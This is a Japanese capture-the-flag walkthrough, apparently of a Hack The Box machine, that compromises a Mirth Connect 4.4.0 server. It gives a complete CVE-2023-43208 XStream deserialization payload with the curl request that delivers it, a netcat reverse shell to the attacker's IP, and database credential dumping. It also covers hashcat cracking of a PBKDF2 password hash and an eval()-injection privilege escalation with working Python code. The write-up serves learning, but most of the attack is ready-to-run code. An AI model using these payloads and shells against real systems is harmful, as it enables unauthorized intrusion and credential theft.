        <jar download="eager" href="webstart/client-lib/httpclient-4.5.13.jar" sha256="G87KYCKVy/05s9g44w8cILxtugjhab6FyoM24Xcov9M="/>
        <jar download="eager" href="webstart/client-lib/istack-commons-runtime-3.0.6.jar" sha256="r7Pdb2yYKzY3TR1m8Nq8nR52JTeX9WjlGYZWwvQQMrU="/>
        <jar download="eager" href="webstart/client-lib/hapi-structures-v24-2.3.jar" sha256="m6ulzJ/p9GGit/n3kid3O2VDZSSGdSgzltNd1UVGFuw="/>
        <jar download="eager" href="webstart/client-lib/commons-lang-2.6.jar" sha256="NKmzkdAArMvPlzkusZAE3/wiKSk1XsdzJONkUQvG8dk="/>
        <jar download="eager" href="webstart/client-lib/commons-beanutils-1.9.3.jar" sha256="rpgEMWYeRxs6wfLVCeOCrgm2CWo+QdSNPxLK05zWz9k="/>
        <jar download="eager" href="webstart/client-lib/regions-2.15.28.jar" sha256="DO+3VI3z+GW/FSgxHWsjJ6ddn3FedIBCeRkdvjUSWc0="/>
        <jar download="eager" href="webstart/client-lib/hk2-utils-2.4.0-b31.jar" sha256="1dSEKIqf2Ocip0f+5elBZJxi6UnRoaLg5RsfdzNluTI="/>
        <extension href="webstart/extensions/scriptfilestep.jnlp"/>
        <extension href="webstart/extensions/textviewer.jnlp"/>
        <extension href="webstart/extensions/dicomviewer.jnlp"/>
        <extension href="webstart/extensions/js.jnlp"/>
        <extension href="webstart/extensions/jdbc.jnlp"/>
        <extension href="webstart/extensions/mapper.jnlp"/>
        <extension href="webstart/extensions/directoryresource.jnlp"/>
        <extension href="webstart/extensions/datapruner.jnlp"/>
        <extension href="webstart/extensions/javascriptrule.jnlp"/>
        <extension href="webstart/extensions/datatype-xml.jnlp"/>
        <extension href="webstart/extensions/datatype-ncpdp.jnlp"/>
        <extension href="webstart/extensions/jms.jnlp"/>
        <extension href="webstart/extensions/datatype-json.jnlp"/>
        <extension href="webstart/extensions/xsltstep.jnlp"/>
        <extension href="webstart/extensions/file.jnlp"/>
        <extension href="webstart/extensions/scriptfilerule.jnlp"/>
        <extension href="webstart/extensions/messagebuilder.jnlp"/>
        <extension href="webstart/extensions/datatype-dicom.jnlp"/>
        <extension href="webstart/extensions/serverlog.jnlp"/>
        <extension href="webstart/extensions/datatype-hl7v3.jnlp"/>
        <extension href="webstart/extensions/datatype-hl7v2.jnlp"/>
        <extension href="webstart/extensions/ws.jnlp"/>
        <extension href="webstart/extensions/javascriptstep.jnlp"/>
        <extension href="webstart/extensions/dashboardstatus.jnlp"/>
        <extension href="webstart/extensions/datatype-raw.jnlp"/>
        <extension href="webstart/extensions/tcp.jnlp"/>
        <extension href="webstart/extensions/datatype-edi.jnlp"/>
        <extension href="webstart/extensions/smtp.jnlp"/>
        <extension href="webstart/extensions/globalmapviewer.jnlp"/>
        <extension href="webstart/extensions/httpauth.jnlp"/>
        <extension href="webstart/extensions/dicom.jnlp"/>
        <extension href="webstart/extensions/imageviewer.jnlp"/>
        <extension href="webstart/extensions/mllpmode.jnlp"/>
        <extension href="webstart/extensions/pdfviewer.jnlp"/>
        <extension href="webstart/extensions/destinationsetfilter.jnlp"/>
        <extension href="webstart/extensions/vm.jnlp"/>
        <extension href="webstart/extensions/http.jnlp"/>
        <extension href="webstart/extensions/doc.jnlp"/>
        <extension href="webstart/extensions/rulebuilder.jnlp"/>
        <extension href="webstart/extensions/datatype-delimited.jnlp"/>
    </resources>
    	
	
    <application-desc main-class="com.mirth.connect.client.ui.Mirth">
        <argument>https://interpreter.htb:443</argument>
        <argument>4.4.0</argument>
    </application-desc>
    
</jnlp>

```

</details>

`Mirth Connect 4.4.0 CVE`でブラウザ検索すると，[CVE-2023-43208](https://nvd.nist.gov/vuln/detail/cve-2023-43208)がヒットした．認証されていないリモートコード実行(RCE)の脆弱性がある．認証されていない攻撃者が特別に細工された XML ペイロードをサーバーに送信できる．攻撃者は，`/api/users` のようなエンドポイントに POST リクエストを送信する．(参考:[CVE-2023-43208 Vulnerability](https://www.huntress.com/threat-library/vulnerabilities/cve-2023-43208), [Writeup for CVE-2023-43208: NextGen Mirth Connect Pre-Auth RCE](https://horizon3.ai/attack-research/disclosures/writeup-for-cve-2023-43208-nextgen-mirth-connect-pre-auth-rce/))

![](./images/3.png)

## 侵入
### 1. RCEの確認
Mirth Connect 4.4.0 は CVE-2023-43208 の影響を受けるバージョンであり，この脆弱性は 認証前のAPIに細工したXMLを送信することで，Mirth Connectの実行権限でOSコマンドを実行できるというものである．この脆弱性の本質は，Mirth Connect が受け取ったXMLを，単なる文字列データとしてではなく，Javaオブジェクトとして復元してしまう点にある．

JavaオブジェクトとXMLを相互変換するためのライブラリであるXStreamにJavaオブジェクトを作らせるためのpayload.xmlを作成する．`<string>id</string>`が今回の実行するコマンドである．(参考:[github](https://github.com/jakabakos/CVE-2023-43208-mirth-connect-rce-poc/blob/master/CVE-2023-43208.py))

最終的に Runtime.getRuntime().exec("id") を実行するための XMLである．
```xml
$ cat > payload.xml <<'EOF'
<sorted-set>
  <string>ABCD</string>
  <dynamic-proxy>
    <interface>java.lang.Comparable</interface>
    <handler class="org.apache.commons.lang3.event.EventUtils$EventBindingInvocationHandler">
      <target class="org.apache.commons.collections4.functors.ChainedTransformer">
        <iTransformers>
          <org.apache.commons.collections4.functors.ConstantTransformer>
            <iConstant class="java-class">java.lang.Runtime</iConstant>
          </org.apache.commons.collections4.functors.ConstantTransformer>
          <org.apache.commons.collections4.functors.InvokerTransformer>
            <iMethodName>getMethod</iMethodName>
            <iParamTypes>
              <java-class>java.lang.String</java-class>
              <java-class>[Ljava.lang.Class;</java-class>
            </iParamTypes>
            <iArgs>
              <string>getRuntime</string>
              <java-class-array/>
            </iArgs>
          </org.apache.commons.collections4.functors.InvokerTransformer>
          <org.apache.commons.collections4.functors.InvokerTransformer>
            <iMethodName>invoke</iMethodName>
            <iParamTypes>
              <java-class>java.lang.Object</java-class>
              <java-class>[Ljava.lang.Object;</java-class>
            </iParamTypes>
            <iArgs>
              <null/>
              <object-array/>
            </iArgs>
          </org.apache.commons.collections4.functors.InvokerTransformer>
          <org.apache.commons.collections4.functors.InvokerTransformer>
            <iMethodName>exec</iMethodName>
            <iParamTypes>
              <java-class>java.lang.String</java-class>
            </iParamTypes>
            <iArgs>
              <string>id</string>
            </iArgs>
          </org.apache.commons.collections4.functors.InvokerTransformer>
        </iTransformers>
      </target>
      <methodName>transform</methodName>
      <eventTypes>
        <string>compareTo</string>
      </eventTypes>
    </handler>
  </dynamic-proxy>
</sorted-set>
EOF
```

curlコマンドでPOSTする．
```bash
curl -k -i \
  -X POST \
  https://interpreter.htb/api/users \
  -H "Content-Type: application/xml" \
  -H "X-Requested-With: OpenAPI" \
  --data-binary @payload.xml
```
500 Server Errorが起きている．結果は返ってきていないが，実行はできている可能性があるので，外部から観測できるコマンドにする．

![](./images/4.png)

payload.xmlの`id`の部分を`ping -c 1 10.10.17.109`に変更する．ipはtun0を参照する．
もう一つの端末で，`sudo tcpdump -ni tun0 icmp`を起動して通信を確認する．
その状態で，もう一度curlコマンドでペイロードをPOSTすると，対象サーバから自分のVPN IPへICMP Echo Requestが来ているので，Mirth Connect上でOSコマンドが実行された．そのため，RCEの成立を確認できた．

(curlコマンドをペイロードにした場合，対象サーバにcurlが入っていない可能性があり，RCEが成立しなかった．)

![](./images/5.png)

### 2. RCEによる侵入
payload.xmlのコマンドを以下に変更．
```bash
nc 10.10.17.109 4444 -e /bin/sh
```
別の端末で`nc -lvnp 4444`を実行した後，ペイロードをcurlコマンドでPOSTすると，侵入することができた．
`whoami`，`id`，`ls -la`を実行すると，以下のような結果となった．

![](./images/6.png)

今いるディレクトリは Mirth Connect のインストールディレクトリである．設定ファイルのconfがあるので，調査する．

```bash
$ ls conf
dbdrivers.xml
log4j2.properties
mirth.properties
```
catコマンドでファイルの内容を調査する．
```bash
$ cat conf/dbdrivers.xml
<!-- 
	Database driver information
	class = the driver class name, cannot be empty
	name = database driver name to be displayed as, cannot be empty
	template = the template for creating the database connection, cannot be empty
	selectLimit = defines the select statement used for retrieving column information, empty means use the generic query (which could be slow)
	alternativeClasses = A comma-separated list of legacy driver classes (optional).
-->
<drivers>
	<driver class="com.mysql.cj.jdbc.Driver" name="MySQL" template="jdbc:mysql://host:port/dbname" selectLimit="SELECT * FROM ? LIMIT 1" alternativeClasses="com.mysql.jdbc.Driver" />
	<driver class="oracle.jdbc.driver.OracleDriver" name="Oracle" template="jdbc:oracle:thin:@host:port:dbname" selectLimit="SELECT * FROM ? WHERE ROWNUM &lt; 2" />
	<driver class="org.postgresql.Driver" name="PostgreSQL" template="jdbc:postgresql://host:port/dbname" selectLimit="SELECT * FROM ? LIMIT 1" />
	<driver class="net.sourceforge.jtds.jdbc.Driver" name="SQL Server/Sybase (jTDS)" template="jdbc:jtds:sqlserver://host:port/dbname" selectLimit="SELECT TOP 1 * FROM ?" />
	<driver class="com.microsoft.sqlserver.jdbc.SQLServerDriver" name="Microsoft SQL Server" template="jdbc:sqlserver://host:port;databaseName=dbname" selectLimit="SELECT TOP 1 * FROM ?" />
	<driver class="org.sqlite.JDBC" name="SQLite" template="jdbc:sqlite:dbfile.db" selectLimit="SELECT * FROM ? LIMIT 1" />
</drivers>
```

```bash
$ cat conf/mirth.properties
# Mirth Connect configuration file

# directories
dir.appdata = /var/lib/mirthconnect
dir.tempdata = ${dir.appdata}/temp

# ports
http.port = 80
https.port = 443

# password requirements
password.minlength = 0
password.minupper = 0
password.minlower = 0
password.minnumeric = 0
password.minspecial = 0
password.retrylimit = 0
password.lockoutperiod = 0
password.expiration = 0
password.graceperiod = 0
password.reuseperiod = 0
password.reuselimit = 0

# Only used for migration purposes, do not modify
version = 4.4.0

# keystore
keystore.path = ${dir.appdata}/keystore.jks
keystore.storepass = 5GbU5HGTOOgE
keystore.keypass = tAuJfQeXdnPw
keystore.type = JCEKS

# server
http.contextpath = /
server.url =

http.host = 0.0.0.0
https.host = 0.0.0.0

https.client.protocols = TLSv1.3,TLSv1.2
https.server.protocols = TLSv1.3,TLSv1.2,SSLv2Hello
https.ciphersuites = TLS_CHACHA20_POLY1305_SHA256,TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256,TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256,TLS_DHE_RSA_WITH_CHACHA20_POLY1305_SHA256,TLS_AES_256_GCM_SHA384,TLS_AES_128_GCM_SHA256,TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384,TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,TLS_RSA_WITH_AES_256_GCM_SHA384,TLS_ECDH_ECDSA_WITH_AES_256_GCM_SHA384,TLS_ECDH_RSA_WITH_AES_256_GCM_SHA384,TLS_DHE_RSA_WITH_AES_256_GCM_SHA384,TLS_DHE_DSS_WITH_AES_256_GCM_SHA384,TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256,TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,TLS_RSA_WITH_AES_128_GCM_SHA256,TLS_ECDH_ECDSA_WITH_AES_128_GCM_SHA256,TLS_ECDH_RSA_WITH_AES_128_GCM_SHA256,TLS_DHE_RSA_WITH_AES_128_GCM_SHA256,TLS_DHE_DSS_WITH_AES_128_GCM_SHA256,TLS_EMPTY_RENEGOTIATION_INFO_SCSV
https.ephemeraldhkeysize = 2048

# If set to true, the Connect REST API will require all incoming requests to contain an "X-Requested-With" header.
# This protects against Cross-Site Request Forgery (CSRF) security vulnerabilities.
server.api.require-requested-with = true

# CORS headers
server.api.accesscontrolalloworigin = *
server.api.accesscontrolallowcredentials = false
server.api.accesscontrolallowmethods = GET, POST, DELETE, PUT
server.api.accesscontrolallowheaders = Content-Type
server.api.accesscontrolexposeheaders =
server.api.accesscontrolmaxage =

# Determines whether or not channels are deployed on server startup.
server.startupdeploy = true

# Determines whether libraries in the custom-lib directory will be included on the server classpath.
# To reduce potential classpath conflicts you should create Resources and use them on specific channels/connectors instead, and then set this value to false.
server.includecustomlib = true

# administrator
administrator.maxheapsize = 512m

# properties file that will store the configuration map and be loaded during server startup
configurationmap.path = ${dir.appdata}/configuration.properties

# The language version for the Rhino JavaScript engine (supported values: 1.0, 1.1, ..., 1.8, es6).
rhino.languageversion = es6

# options: derby, mysql, postgres, oracle, sqlserver
database = mysql

# examples:
#   Derby                       jdbc:derby:${dir.appdata}/mirthdb;create=true
#   PostgreSQL                  jdbc:postgresql://localhost:5432/mirthdb
#   MySQL                       jdbc:mysql://localhost:3306/mirthdb
#   Oracle                      jdbc:oracle:thin:@localhost:1521:DB
#   SQL Server/Sybase (jTDS)    jdbc:jtds:sqlserver://localhost:1433/mirthdb
#   Microsoft SQL Server        jdbc:sqlserver://localhost:1433;databaseName=mirthdb
#   If you are using the Microsoft SQL Server driver, please also specify database.driver below 
database.url = jdbc:mariadb://localhost:3306/mc_bdd_prod

# If using a custom or non-default driver, specify it here.
# example:
# Microsoft SQL server: database.driver = com.microsoft.sqlserver.jdbc.SQLServerDriver
# (Note: the jTDS driver is used by default for sqlserver)
database.driver = org.mariadb.jdbc.Driver

# Maximum number of connections allowed for the main read/write connection pool
database.max-connections = 20
# Maximum number of connections allowed for the read-only connection pool
database-readonly.max-connections = 20

# database credentials
database.username = mirthdb
database.password = MirthPass123!

#On startup, Maximum number of retries to establish database connections in case of failure
database.connection.maxretry = 2

#On startup, Maximum wait time in milliseconds for retry to establish database connections in case of failure
database.connection.retrywaitinmilliseconds = 10000

# If true, various read-only statements are separated into their own connection pool.
# By default the read-only pool will use the same connection information as the master pool,
# but you can change this with the "database-readonly" options. For example, to point the
# read-only pool to a different JDBC URL:
#
# database-readonly.url = jdbc:...
# 
database.enable-read-write-split = true
```
この中で，重要そうな情報が以下である．データベースアドレスと認証情報をりようして，MySQLを使用している．
```
database.url = jdbc:mariadb://localhost:3306/mc_bdd_prod

database.username = mirthdb
database.password = MirthPass123!
```
まず，データベースのテーブルを表示した．PERSONとPERSON_PASSWORDテーブルが存在することが分かった．
```bash
$ mysql -u mirthdb -pMirthPass123! mc_bdd_prod -e "SHOW TABLES;"
Tables_in_mc_bdd_prod
ALERT
CHANNEL
CHANNEL_GROUP
CODE_TEMPLATE
CODE_TEMPLATE_LIBRARY
CONFIGURATION
DEBUGGER_USAGE
D_CHANNELS
D_M1
D_MA1
D_MC1
D_MCM1
D_MM1
D_MS1
D_MSQ1
EVENT
PERSON
PERSON_PASSWORD
PERSON_PREFERENCE
SCHEMA_INFO
SCRIPT
```
PERSONのテーブルの内容を表示させる．`sedric`というユーザーがいることが分かった．
PERSON_PASSWORDのテーブルの内容を表示させると，`u/+LBBOUnadiyFBsMOoIDPLbUR0rk59kEkPU17itdrVWA/kLMt3w+w==`というパスワードであることが分かった．
```bash
mysql -u mirthdb -pMirthPass123! mc_bdd_prod -e "SELECT * FROM PERSON"
ID	USERNAME	FIRSTNAME	LASTNAME	ORGANIZATION	INDUSTRY	EMAIL	PHONENUMBER	DESCRIPTION	LAST_LOGIN	GRACE_PERIOD_START	STRIKE_COUNT	LAST_STRIKE_TIME	LOGGED_IN	ROLE	COUNTRY	STATETERRITORY	USERCONSENT
2	sedric				NULL				2025-09-21 17:56:02	NULL	0	NULL	\0	NULL	United States	NULL	0
```

```bash
mysql -u mirthdb -pMirthPass123! mc_bdd_prod -e "SELECT * FROM PERSON_PASSWORD"
PERSON_ID	PASSWORD	PASSWORD_DATE
2	u/+LBBOUnadiyFBsMOoIDPLbUR0rk59kEkPU17itdrVWA/kLMt3w+w==	2025-09-19 09:22:28
```
### 3. パスワードの複合
パスワードは暗号化されているので，平文のパスワードを知るために，暗号化の種類を調べた．[4.4.0のアップグレードガイド](https://github.com/nextgenhealthcare/connect/wiki/4.4.0---Upgrade-Guide)によると，デフォルトのダイジェスト/ハッシュアルゴリズムをSHA256からPBKDF2WithHmacSHA256に変更された．そして，デフォルトの反復回数を1000回から600000回に変更されている．
![](./images/7.png)

[githubのページ](https://github.com/nextgenhealthcare/connect)でMirth Connect 4.4.0のコードを入手し，VSCode上で`salt `と検索．その中で，`Pre22PasswordChecker.java`というファイルがあることが分かり，パスワードの構造が確認できた．

![](./images/8.png)

取得したパスワード値`u/+LBBOUnadiyFBsMOoIDPLbUR0rk59kEkPU17itdrVWA/kLMt3w+w==`は末尾に `==` を含み，Base64で使用される文字種のみで構成されていたため，Base64エンコードされた値であると推測した．実際に `base64 -d` でデコードしたところ40バイトのバイナリとなり，Mirth Connect 4.4系の形式である「8バイトのsalt + 32バイトのPBKDF2-HMAC-SHA256導出値」と一致した．
```bash
$echo 'u/+LBBOUnadiyFBsMOoIDPLbUR0rk59kEkPU17itdrVWA/kLMt3w+w==' | base64 -d | xxd -p -c 256
bbff8b0413949da762c8506c30ea080cf2db511d2b939f641243d4d7b8ad76b55603f90b32ddf0fb
```

hashcatでパスワードを入手するために，[Hashcatの例](https://hashcat.net/wiki/doku.php?id=example_hashes)を見て，フォーマットをそろえる．
![](./images/10.png)

この[ページ](https://hashcat.net/forum/thread-7854.html)を見ると，モード10900の形式が分かった．
`"sha256", ":", iterations, ":", base64 salt, ":", base64 digest`であり，ソルトとハッシュはbase64の形式である．
![](./images/11.png)

`bbff8b0413949da762c8506c30ea080cf2db511d2b939f641243d4d7b8ad76b55603f90b32ddf0fb`の最初の16文字8バイト(ソルト)を残りのバイト(ハッシュ)から分離し，Base64形式にエンコードする．
```bash
$echo 'bbff8b0413949da7' | xxd -r -p | base64    
u/+LBBOUnac=
```

```bash
$echo '62c8506c30ea080cf2db511d2b939f641243d4d7b8ad76b55603f90b32ddf0fb' | xxd -r -p | base64
YshQbDDqCAzy21EdK5OfZBJD1Ne4rXa1VgP5CzLd8Ps=
```
hashcatのモード10900の形式にすると，以下のようになる．
```bash
sha256:600000:u/+LBBOUnac=:YshQbDDqCAzy21EdK5OfZBJD1Ne4rXa1VgP5CzLd8Ps=
```
これをhash.txtに保存する．
```bash
echo "sha256:600000:u/+LBBOUnac=:YshQbDDqCAzy21EdK5OfZBJD1Ne4rXa1VgP5CzLd8Ps=" > hash.txt
```

ハッシュクラッキングを行う．
```bash
hashcat -m 10900 hash.txt /usr/share/wordlists/rockyou.txt
```
クラッキングにより，パスワードは`snowflake1`であることが分かった．
```bash
sha256:600000:u/+LBBOUnac=:YshQbDDqCAzy21EdK5OfZBJD1Ne4rXa1VgP5CzLd8Ps=:snowflake1
```
![](images/12.png)
### 4. ssh接続
`sedric`と`snowflake1`という認証情報を使いSSH接続を行う．
userフラグを入手

![](images/13.png)

## 権限昇格
### 1. 内部調査


<details><summary>基本列挙コマンド</summary>

```bash
id                    # 現在のユーザーのUID/GID, 所属グループを表示
whoami                # 現在のユーザー名を表示
hostname              # ホスト名 (環境識別に有用)
uname -a              # カーネルバージョン・OS情報の表示
cat /etc/os-release   # ディストリビューション情報(Ubuntu/Debianなど)
env                   # 環境変数の一覧 (PATHやLD_*を確認)
sudo -l               # 「このユーザーがsudoで実行可能なコマンド」を列挙
groups                # 所属グループ一覧 (docker, Lxd等のの危険グループも)
df -h                 # ファイルシステム状況 (noexec, nosuidのマウントオプション確認材料)
mount                 # マウント詳細 (権限昇格抑止系オプションの確認)
ps aux                # 実行中プロセス (権限ミスや機密情報の露出)
crontab -l            # 現在ユーザーのcrontabを表示
net
```
</details>

`ps aux`を実行するとrootで動くプロセスが多数存在した．COMMAND 列のプロセス名が [ ] （角括弧）で囲まれているものは，カーネルスレッド（Kernel Threads）を指しており，Linuxカーネル自体が動作させるためのプロセスなので，無視する．`ps aux | grep -v "\["`カーネルスレッドを除いて見やすくし，プロセスを確認すると，`/usr/local/bin/notif.py` がroot権限で実行されていた．`/usr/local/bin` 配下の独自スクリプトがrootで動作している場合，そのスクリプトが参照するファイルや外部コマンドの扱いによって権限昇格につながる可能性がある．そのため，当該スクリプトを重点的に調査した．

[psコマンド](https://linux.joho.info/command/ps/)
```bash
root        3542  0.0  0.7  39872 31176 ?        Ss   08:35   0:04 /usr/bin/python3 /usr/local/bin/notif.py
```

![alt text](images/14.png)

### 2. notif.pyの調査
catコマンドで内容を確認した．このスクリプトから，患者情報を含むXMLメッセージを処理するように設計された，ローカルで動作するFlaskベースの通知サーバーが明らかになった．ヘッダーのコメントによると，同一マシン上で動作するMirth Connectから事前にフォーマットされたデータを含むリクエストのみを受け付けつけるよう設計されている(`app.run("127.0.0.1",54321, threaded=True)`)．また，ローカルへのリクエストへのアクセスを制限している(`if request.remote_addr != "127.0.0.1":`)．

受信したXMLを解析し，特定のタグを抽出する．姓名，sender_app，タイムスタンプ，生年月日，性別をフォーマットし，通知を`USER_DIR = "/var/secure-health/patients/";`に書き込む．

入力チェックとして`pattern = re.compile(r"^[a-zA-Z0-9._'\"(){}=+/]+$")`があり，空白文字を含むコマンドは入力できない．

最終的なユーザーの入力は`return eval(f"f'''{template}'''")`で関数呼び出しに使用されている．ここが重大な危険である．evalは入力文字列が実行可能なPythonコードであれば，root権限で任意のコードを実行してしまう．

待ち受けは`http://127.0.0.1:54321/addPatient`で行っている．

<details><summary>notif.py</summary>

```Python
#!/usr/bin/env python3
"""
Notification server for added patients.
This server listens for XML messages containing patient information and writes formatted notifications to files in /var/secure-health/patients/.
It is designed to be run locally and only accepts requests with preformated data from MirthConnect running on the same machine.
It takes data interpreted from HL7 to XML by MirthConnect and formats it using a safe templating function.
"""
from flask import Flask, request, abort
import re
import uuid
from datetime import datetime
import xml.etree.ElementTree as ET, os

app = Flask(__name__)
USER_DIR = "/var/secure-health/patients/"; os.makedirs(USER_DIR, exist_ok=True)

def template(first, last, sender, ts, dob, gender):
    pattern = re.compile(r"^[a-zA-Z0-9._'\"(){}=+/]+$")
    for s in [first, last, sender, ts, dob, gender]:
        if not pattern.fullmatch(s):
            return "[INVALID_INPUT]"
    # DOB format is DD/MM/YYYY
    try:
        year_of_birth = int(dob.split('/')[-1])
        if year_of_birth < 1900 or year_of_birth > datetime.now().year:
            return "[INVALID_DOB]"
    except:
        return "[INVALID_DOB]"
    template = f"Patient {first} {last} ({gender}), {{datetime.now().year - year_of_birth}} years old, received from {sender} at {ts}"
    try:
        return eval(f"f'''{template}'''")
    except Exception as e:
        return f"[EVAL_ERROR] {e}"

@app.route("/addPatient", methods=["POST"])
def receive():
    if request.remote_addr != "127.0.0.1":
        abort(403)
    try:
        xml_text = request.data.decode()
        xml_root = ET.fromstring(xml_text)
    except ET.ParseError:
        return "XML ERROR\n", 400
    patient = xml_root if xml_root.tag=="patient" else xml_root.find("patient")
    if patient is None:
        return "No <patient> tag found\n", 400
    id = uuid.uuid4().hex
    data = {tag: (patient.findtext(tag) or "") for tag in ["firstname","lastname","sender_app","timestamp","birth_date","gender"]}
    notification = template(data["firstname"],data["lastname"],data["sender_app"],data["timestamp"],data["birth_date"],data["gender"])
    path = os.path.join(USER_DIR,f"{id}.txt")
    with open(path,"w") as f:
        f.write(notification+"\n")
    return notification

if __name__=="__main__":
    app.run("127.0.0.1",54321, threaded=True)

```
</details>

### 3. rootフラグの取得
Pythonの requests モジュールを使って、ローカルで動作している /addPatient エンドポイントへPOSTリクエストを送信した．firstnameにrootフラグを表示させるコマンドを入力した．`eval()` により f-string として評価するため，`open('/root/root.txt').read()` がroot権限で実行される．その結果，レスポンス内に `/root/root.txt` の内容が含まれ、rootフラグを取得できた
```Python
python3 - << 'EOF'
import requests

url = "http://127.0.0.1:54321/addPatient"

xml = """<patient>
  <firstname>{open('/root/root.txt').read()}</firstname>
  <lastname>A</lastname>
  <sender_app>Mirth</sender_app>
  <timestamp>20260516</timestamp>
  <birth_date>01/01/2000</birth_date>
  <gender>M</gender>
</patient>
"""

r = requests.post(url, data=xml)
print(r.text)
EOF
```

![](images/15.png)